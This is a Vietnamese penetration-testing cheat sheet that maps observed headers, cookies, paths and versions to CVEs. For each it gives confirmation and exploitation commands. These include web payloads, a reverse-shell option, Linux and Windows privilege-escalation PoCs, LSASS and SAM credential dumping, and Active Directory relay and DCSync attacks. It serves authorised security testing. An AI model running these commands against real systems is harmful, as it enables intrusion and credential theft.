# 13. DẤU HIỆU NHẬN DIỆN CVE / LỖ HỔNG

> Mục tiêu: từ một dấu hiệu quan sát được (header, version, path, lỗi, hành vi) -> xác định sản phẩm/phiên bản -> chọn CVE/lỗ hổng -> lệnh xác nhận -> lệnh khai thác.
> Nguyên tắc: **không kết luận CVE chỉ dựa vào 1 dấu hiệu**; phải xác nhận bằng version + hành vi + PoC.

## 1. Quy trình xác nhận CVE

1. **Nhận diện sản phẩm**: header, HTML, cookie, path, banner, lỗi.
2. **Xác định phiên bản**: header, `generator`, `/version`, `/about`, banner nmap, file JS/CSS, lỗi.
3. **Đối chiếu CVE**: `searchsploit`, `nuclei`, bảng bên dưới.
4. **Xác nhận**: chạy bước kiểm tra nhẹ (marker, version check, `--check`) trước khi khai thác.
5. **Khai thác**: chạy PoC; kiểm tra output/shell.
6. **Ghi lại**: command, output, screenshot.

## 2. Dấu hiệu Web: quan sát gì?

### 2.1 Header / response

```bash
curl -skI http://<IP>
curl -sk http://<IP> | head -100
```

| Header / giá trị | Gợi ý |
|---|---|
| `Server: Apache/2.4.x (Ubuntu)` | Linux + Apache; kiểm tra PHP, path traversal, CVE Apache |
| `Server: nginx/1.x` | Nginx; kiểm tra misconfig, alias, PHP-FPM |
| `Server: Microsoft-IIS/10.0` | IIS; ASP.NET, NemesIIS |
| `X-Powered-By: PHP/8.4.26` | PHP; PHP2Shell, PHP-CGI, LFI, upload |
| `X-Powered-By: ASP.NET` / `X-AspNet-Version` | ASP.NET; NemesIIS |
| `X-Powered-By: Express` | Node.js/Express |
| `X-Powered-By: Servlet/...` / `Server: Apache-Coyote/1.1` | Tomcat |
| `X-Jenkins: 2.x` | Jenkins |
| `X-Generator: WordPress 6.x` | WordPress |
| `Set-Cookie: PHPSESSID=` | PHP |
| `Set-Cookie: JSESSIONID=` | Java/Tomcat |
| `Set-Cookie: ASP.NET_SessionId=` | ASP.NET |
| `Set-Cookie: CraftSessionId=` | Craft CMS |
| `Set-Cookie: roundcube_sessid=` | Roundcube |
| `Set-Cookie: _gitlab_session=` | GitLab |
| `Set-Cookie: auth_token=` (JWT) | Ứng dụng custom/JWT |
| `WWW-Authenticate: Basic` | Basic auth; thử default creds |
| `WWW-Authenticate: NTLM` | Windows auth; có thể relay |

### 2.2 HTML / meta / static paths

| Dấu hiệu | Sản phẩm |
|---|---|
| `/wp-content/`, `/wp-includes/`, `wp-json` | WordPress |
| `/sites/default/files/`, `Drupal` | Drupal |
| `/administrator/`, `option=com_`, `/media/` | Joomla |
| `/_next/static/`, `__NEXT_DATA__`, `Next.js` | Next.js |
| `/static/app.js`, `Flask`, `Werkzeug` | Flask/Python |
| `Whitelabel Error Page` | Spring Boot |
| `Whoops`, `Laravel` | Laravel |
| `/actuator`, `/swagger-ui`, `/v2/api-docs` | Spring Boot |
| `/certsrv/` | ADCS Web Enrollment |
| `/manager/html`, `/host-manager` | Tomcat |
| `/script`, `/jnlpJars/jenkins-cli.jar` | Jenkins |
| `/users/sign_in`, `/api/v4/` | GitLab |
| `/_task=login`, `roundcube` | Roundcube |
| `/admin/login`, `Craft` | Craft CMS |
| `/login.do`, `ServiceNow` | ServiceNow |
| `/irj/portal`, `/developmentserver/` | SAP NetWeaver |
| `/WebInterface/`, `CrushFTP` | CrushFTP |
| `/login.html`, `TeamCity` | TeamCity |

### 2.3 Cookie / token

| Cookie | Ý nghĩa |
|---|---|
| `PHPSESSID` | PHP session; PHP2Shell, LFI |
| `JSESSIONID` | Java; Tomcat/Spring |
| `ASP.NET_SessionId` | ASP.NET |
| `CraftSessionId` | Craft CMS |
| `roundcube_sessid` | Roundcube |
| `_gitlab_session` | GitLab |
| `auth_token` / `jwt` | JWT; decode, sửa role |
| `session` (Flask) | Flask session; có thể đọc nếu có secret key |

### 2.4 Lỗi / hành vi

| Dấu hiệu | Gợi ý |
|---|---|
| Lỗi SQL (`You have an error in your SQL syntax`, `SQLSTATE`) | SQLi |
| Lỗi template (`TemplateSyntaxError`, `Freemarker`, `Twig`) | SSTI |
| Lỗi XML parser, `DOCTYPE` | XXE |
| `Invalid %-encoding` (GitLab) | CVE-2026-85706 |
| `NEMESIIS-RCE` / header `X-NemesIIS` | NemesIIS đã chạy |
| `Set-Cookie: PHPSESSID` lạ sau request OOM | PHP2Shell |
| Upload thành công nhưng file không thực thi | kiểm tra đường dẫn/extension/Content-Type |
| Redirect tới `/certsrv/` | ADCS Web Enrollment |
| Trang yêu cầu đăng nhập NTLM | relay/coercion |

## 3. Bảng CVE Web 2024-2026: dấu hiệu -> xác nhận -> khai thác

| CVE / tên | Dấu hiệu nhận diện | Lệnh xác nhận | Khai thác |
|---|---|---|---|
| **CVE-2026-109618/109619 PHP2Shell** | PHP 5.4-8.5.11; `session.upload_progress.enabled=On`; `PHPSESSID`; bất kỳ app PHP nào | `python3 poc_109618.py -u http://<IP>/index.php` | `python3 poc_109618.py -u http://<IP>/index.php -c 'id>px.php' --fetch /px.php` |
| **CVE-2026-142748 NemesIIS** | IIS + ASP.NET Framework 3.5/4.6.2-4.8.1; `X-AspNet-Version`; `.aspx` | `python3 poc.py --target http://<IP>` (marker) | `nemesiis_poc.py --target http://<IP> --cmd whoami`; `--interactive` |
| **CVE-2026-85706 GitLab** | GitLab CE/EE 18.7-19.3.1; `_gitlab_session`; có public project | `python3 exploit.py http://<IP> --check` | `python3 exploit.py http://<IP> --read /etc/passwd`; `--read .../gitlab-secrets.json` |
| **CVE-2025-55182 React2Shell** | Next.js App Router 14.3-16.0.6; React 19.0-19.2; `/_next/`; `Next-Action` | `python3 react2shell-poc.py -t http://<IP> --check` | `-c 'id'`; `--revshell --lhost ... --lport ...` |
| **CVE-2025-29927 Next.js** | Next.js < 12.3.5/13.5.9/14.2.25/15.2.3; middleware auth | `curl -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' http://<IP>/admin` | Bypass -> admin -> upload/template RCE |
| **CVE-2025-24813 Tomcat** | Tomcat 9.0.0-9.0.98/10.1.0-10.1.34/11.0.0-11.0.2; `readonly=false`; PersistentManager | `curl -X PUT http://<IP>:8080/test.txt -d test` | `python3 exploit.py <url> <payload.ser> <session> <trigger>` |
| **CVE-2025-49113 Roundcube** | Roundcube <= 1.5.9/1.6.10; `roundcube_sessid`; cần creds | `curl -s http://<IP>/ | grep -i roundcube` | `python3 CVE-2025-49113.py <url> <user> <pass> <cmd>` |
| **CVE-2025-32432 Craft CMS** | Craft CMS <= 5.6.16; `CraftSessionId`; `/admin/login` | `python3 exploit.py -u http://<IP> -c 'id'` | `python3 exploit.py -u http://<IP> -c 'id'` |
| **CVE-2024-4577 PHP-CGI** | Windows + PHP CGI (XAMPP); PHP 8.1<8.1.29, 8.2<8.2.20, 8.3<8.3.8; locale CJK | `curl "http://<IP>/php-cgi/php-cgi.exe?%ADd+allow_url_include%3D1"` | `python3 watchTowr-vs-php_cve-2024-4577.py -c "<?php system('whoami');?>" -t http://<IP>/test.php` |
| **CVE-2024-23897 Jenkins** | Jenkins <= 2.441/LTS 2.426.2; `X-Jenkins`; `/jnlpJars/jenkins-cli.jar` | `java -jar jenkins-cli.jar -s http://<IP>:8080 -http help 1 "@/etc/passwd"` | Đọc `master.key`/`secret.key`/`initialAdminPassword` -> RCE |
| **CVE-2024-27198 TeamCity** | TeamCity <= 2023.11.3; `/login.html`; port 8111 | `python3 RCity.py -t http://<IP>:8111 -c id` | Tạo admin/RCE |
| **CVE-2024-4040 CrushFTP** | CrushFTP v10; `/WebInterface/` | `python3 CVE-2024-4040.py http://<IP>:8080 --valid_username crushadmin` | Auth bypass/file read/RCE |
| **CVE-2024-4879 ServiceNow** | ServiceNow; `/login.do`; `ServiceNow` | `nuclei -t servicenow.yaml -l targets.txt` | Jelly template injection -> RCE |
| **CVE-2025-31324 SAP** | SAP NetWeaver; port 50000; `/irj/portal` | `curl http://<IP>:50000/developmentserver/metadatauploader` | `python3 PoC.py --host ... --endpoint /developmentserver/metadatauploader --file shell.jsp` |
| **CVE-2024-37085 ESXi** | VMware ESXi; AD joined | Kiểm tra ESXi/AD | Tạo group `ESX Admins` + user -> admin ESXi |
| **CVE-2023-6553 Backup Migration** | WordPress plugin Backup Migration <= 1.3.7 | `wpscan --url ... -e ap` thấy plugin | LFI + php filter chain -> RCE |
| **CVE-2023-23752 Joomla** | Joomla 4.0-4.2.7 | `joomscan -u http://<IP>` | `/api/index.php/v1/config/application?public=true` -> creds |
| **CVE-2023-4911 Looney Tunables** | glibc 2.34-2.38 | `ldd --version` | PoC glibc tunables -> root |
| **CVE-2023-0386 OverlayFS** | Kernel < 6.2; overlayfs | `cat /proc/filesystems | grep overlay` | PoC overlayfs -> root |

## 4. Dấu hiệu Linux kernel / local LPE

```bash
uname -r; cat /proc/version; cat /etc/os-release
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null
unshare -Urn true && echo "userns OK"
sudo -V 2>/dev/null | head -3
pkexec --version 2>/dev/null
ldd --version | head -1
lsmod | grep -E 'nf_tables|esp4|esp6|rxrpc|overlay'
cat /proc/filesystems | grep overlay
```

| CVE / tên | Dấu hiệu / điều kiện | Xác nhận / khai thác |
|---|---|---|
| **CopyFail CVE-2026-31431** | Kernel 2017 -> patch 2026-04; hầu hết distro; AF_ALG | `python3 PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py`; hoặc `PoC/copy-fail-c/exploit` |
| **DirtyFrag CVE-2026-43284/43500** | Kernel 2017/2023 -> 2026-05; xfrm-ESP/RxRPC; userns | `gcc -O0 -Wall -o exp exp.c -lutil && ./exp` (repo `V4bel/dirtyfrag`) |
| **Fragnesia CVE-2026-46300** | Kernel 2026-05; ESP-in-TCP; userns | `python3 PoC/CVE-2026-46300/CVE-2026-46300.py` hoặc `gcc -O2 -w fragnesia.c -o exp && ./exp; /usr/bin/su` |
| **DirtyClone CVE-2026-43503** | Kernel 2026-05; userns + netns | `gcc -O2 -o dc PoC/CVE-2026-43503/CVE-2026-43503.c && ./dc` |
| **pedit COW CVE-2026-46331** | Kernel 5.18-7.1-rc7; net/sched act_pedit; userns | `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` (`make; ./packet_edit_meme`; Ubuntu `--ubuntu`) |
| **ptrace CVE-2026-46333** | Kernel <=6.15; ptrace/pidfd_getfd | `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` |
| **CVE-2024-1086** | Kernel 5.14-6.6; `nf_tables`; userns | `cd PoC/CVE-2024-1086; make; ./exploit` |
| **CVE-2024-0582** | Kernel 6.4-6.7.1; io_uring | repo `ysanatomic/io_uring_LPE-CVE-2024-0582` |
| **CVE-2025-32463** | `sudo -V` 1.9.14-1.9.17 | `PoC/CVE-2025-32463-sudo-chwoot/sudo-chwoot.sh` |
| **CVE-2023-4911** | glibc 2.34-2.38 | PoC Looney Tunables |
| **CVE-2023-0386** | Kernel < 6.2; overlayfs; userns | PoC overlayfs |
| **CVE-2023-32233** | Kernel 5.1-6.3.1; nf_tables | PoC nf_tables |
| **PwnKit CVE-2021-4034** | `pkexec --version` <= 0.120 | `PwnKit` / `PwnKit32` |
| **DirtyPipe CVE-2022-0847** | Kernel 5.8-5.16.10 | `exploit-1` |

**Lưu ý:** với CopyFail/DirtyFrag/Fragnesia/DirtyClone, không reboot; kiểm tra `unshare -Urn true`; sau khi root có thể `echo 3 > /proc/sys/vm/drop_caches`.

## 5. Dấu hiệu Windows service / DLL / token

```cmd
whoami /all
whoami /priv
sc qc <SERVICE>
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
icacls "C:\Program Files"
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Users" *
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

| Dấu hiệu | Kết luận | Khai thác |
|---|---|---|
| `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` | Token impersonation | GodPotato/PrintSpoofer/SigmaPotato -> SYSTEM |
| `SeBackupPrivilege` | Đọc SAM/SYSTEM/NTDS | `reg save`, `diskshadow`, `robocopy /B` |
| `SeTakeOwnershipPrivilege` | Chiếm file | `takeown`, `icacls` |
| `SeDebugPrivilege` | Dump LSASS | procdump, mimikatz |
| Service `PathName` không quote + có space | Unquoted service path | Ghi exe vào thư mục cha, restart |
| `accesschk` báo `SERVICE_CHANGE_CONFIG` | Weak service ACL | `sc config binPath=...` |
| `icacls` báo `(M)`/`(F)` cho user | Weak binary/folder | Thay binary, restart |
| Service thiếu DLL / thư mục writable | DLL hijacking | Compile DLL, đặt đúng chỗ, restart |
| `AlwaysInstallElevated=1` | MSI privesc | `msfvenom -f msi`, `msiexec` |
| Scheduled task script writable | Task hijack | Sửa script/exe |
| `unattend.xml`, PS history, config có creds | Credential leak | `runas`, evil-winrm, psexec |

## 6. Dấu hiệu Windows kernel CVE

```cmd
wmic os get caption,version,buildnumber
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
cmd /c ver
```

| CVE / tên | Dấu hiệu / phiên bản | Khai thác |
|---|---|---|
| **RoguePlanet CVE-2026-50656** | Win10/11 (không Server); Defender bật | `RoguePlanet.exe` (repo `MSNightmare/RoguePlanet`) |
| **Dark Elevator CVE-2026-50343** | Win11 25H2; `InstallService` registry writable | `exploit.ps1 -PayloadDll ...`; hoặc `isrun.exe shell` |
| **TrustedHive CVE-2026-81963** | Win11 23H2-26H1/Server 2025; CBS COM | `TrustedHive_PoC.exe`; hoặc `dpx_watcher.exe` + `dpx_client.exe` |
| **CVE-2026-68820 afd.sys** | Win10/11/Server; build < 2026-08 | PoC afd.sys |
| **CVE-2026-85880 ALPC** | Win10 1809+/Server 2019+; build < 2026-09 | PoC ALPC |
| **CVE-2026-21519 DWM** | Win10/11 | PoC DWM |
| **CVE-2026-33824 IKEEXT** | Windows IKEEXT; port 500/4500 | PoC remote |
| **CVE-2025-29824 CLFS** | Win10/11; build < 2025-04 | `PoC/CVE-2025-29824/win10_poc` / `win11_poc` |
| **CVE-2025-62215** | Windows kernel race | `PoC/CVE-2025-62215_Windows_Kernel_PE/` |
| **CVE-2024-30088** | Win10/Server 2022; build < 2024-06 | PoC Win32k |
| **CVE-2023-21768** | Win10/Server 2022; afd.sys | PoC afd.sys |

## 7. Dấu hiệu AD / ADCS

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

| Dấu hiệu | Kết luận | Khai thác |
|---|---|---|
| `nxc smb` báo OS build 26100 / Server 2025 | Có thể BadSuccessor | `nxc ldap -M badsuccessor`; nếu vulnerable -> tạo dMSA |
| `nxc ldap -M adcs` thấy CA; `certipy find` ESC1 | ADCS ESC1 | `certipy req -upn administrator` -> `certipy auth` |
| `/certsrv/` mở; `certipy find` ESC8 | ADCS ESC8 | `ntlmrelayx --adcs --template DomainController` + coerce |
| `certipy find` ESC17 | ADCS ESC17 (2026) | Request SAN theo hướng dẫn |
| ADCS + CA + DC chưa patch 7/2026 | Certighost | `certighost.py -d ... -u ... -p ... --dc-ip ...` |
| LDAP signing bật; DC chưa patch 10/2026 | LDAP Switcheroo | `CVE-2026-70229.py --probe` -> `--rbcd`/`--shadow` + coerce |
| SMB signing off; tạo được DNS record | NTLM Reflection | `nxc smb -M ntlm_reflection`; `CVE-2025-33073.py` |
| `coerce_plus` vulnerable | Coercion | Kết hợp relay (ADCS/SMB/LDAP) |
| `nxc ldap -M maq` > 0 | RBCD | `addcomputer` + `rbcd` + `getST` |
| BloodHound có GenericAll/WriteDACL/ForceChangePassword | ACL abuse | `impacket-dacledit/owneredit/changepasswd` |
| Có quyền replication/DA | DCSync | `impacket-secretsdump -just-dc` |

## 8. Dấu hiệu dịch vụ không phải web

| Dịch vụ | Quan sát gì | Lệnh |
|---|---|---|
| SMB | OS build, domain, signing, SMBv1, shares, users | `nxc smb`, `smbclient -L`, `enum4linux -a` |
| LDAP | rootDSE, naming context, users, ADCS | `nxc ldap`, `ldapsearch -x -H ldap://... -s base` |
| RDP | NTLM info, encryption | `nmap --script rdp-ntlm-info`, `nxc rdp` |
| WinRM | port 5985/5986, auth | `nxc winrm`, `evil-winrm` |
| FTP | banner, anonymous | `nxc ftp`, `ftp`, `hydra` |
| SSH | banner, auth methods | `nxc ssh`, `ssh -v` |
| NFS | export list, no_root_squash | `showmount -e`, `mount` |
| SNMP | community, sysDescr, processes | `snmpwalk -v2c -c public` |
| Redis | version, unauth, config | `redis-cli info`, `config get dir` |
| MySQL | version, root no pass | `nxc mysql`, `mysql -h` |
| MSSQL | version, sa no pass | `nxc mssql`, `impacket-mssqlclient` |
| Tomcat | manager, version | `/manager/html`, `nmap` |
| Jenkins | version, CLI, script console | `X-Jenkins`, `/script` |

## 9. Cách đọc output tool

### whatweb

```bash
whatweb -a 3 http://<IP>
```
- Xem plugin list: `WordPress[6.x]`, `Apache[2.4.58]`, `PHP[8.4.26]`, `JQuery`, `Bootstrap`, `Next.js`, `GitLab`.
- Version -> `searchsploit`.

### gobuster / ffuf / feroxbuster

- `200` -> path tồn tại.
- `301/302` -> redirect; theo dõi `Location`.
- `401/403` -> path tồn tại nhưng cần auth; thử bypass, credential.
- `500` -> có thể lỗi ứng dụng; kiểm tra tham số.
- Luôn thử thêm extension: `.php`, `.bak`, `.old`, `.txt`, `.zip`, `.js`, `.json`, `.config`.

### wpscan

- `Plugin: <name> - <version>` -> `searchsploit <name> <version>`.
- `Config backup: wp-config.php.bak` -> tải về.
- `User(s) identified` -> username list cho brute force.
- `Theme` -> CVE theme.

### nuclei

```bash
nuclei -u http://<IP> -tags cve -severity critical,high
nuclei -u http://<IP> -t /path/to/template.yaml
```
- Xem `[cve-id] [matched-at]`; xác nhận lại bằng PoC trước khi khai thác.

### nxc

- `Pwn3d!` -> credential có quyền admin/local admin.
- `[+]` -> tìm thấy user/share/credential.
- `SMB signing: False` -> có thể relay.
- `OS: Windows Server 2025 Build 26100` -> BadSuccessor/Certighost.
- `(Guest)` / `(Null)` -> null session.

### certipy

- `ESC1` -> template vulnerable; xem `Template Name`, `CA Name`.
- `ESC8` -> Web Enrollment endpoint; xem URL.
- `ESC17` -> template mới.
- `Certificate Templates` -> enrollment rights.

### BloodHound

- Edges: `GenericAll`, `GenericWrite`, `WriteOwner`, `WriteDACL`, `ForceChangePassword`, `AddMember`, `WriteSPN`, `AllowedToAct`, `DCSync`, `CanRDP`, `CanPSRemote`, `ExecuteDCOM`.
- Tìm đường ngắn nhất tới `Domain Admins`.

## 10. Tránh false positive

- Chỉ thấy version cũ chưa chắc vulnerable: phải kiểm tra patch/config (ví dụ Tomcat cần `readonly=false` + PersistentManager; PHP2Shell cần `session.upload_progress`; ESC8 cần `/certsrv/` + NTLM).
- PoC chạy nhưng không có marker/shell: kiểm tra lại target, version, tham số.
- `nmap` script `vuln` có thể báo nhầm; xác nhận bằng PoC.
- Sau khi có shell: xác nhận `id`/`whoami`, không chỉ dựa vào banner.
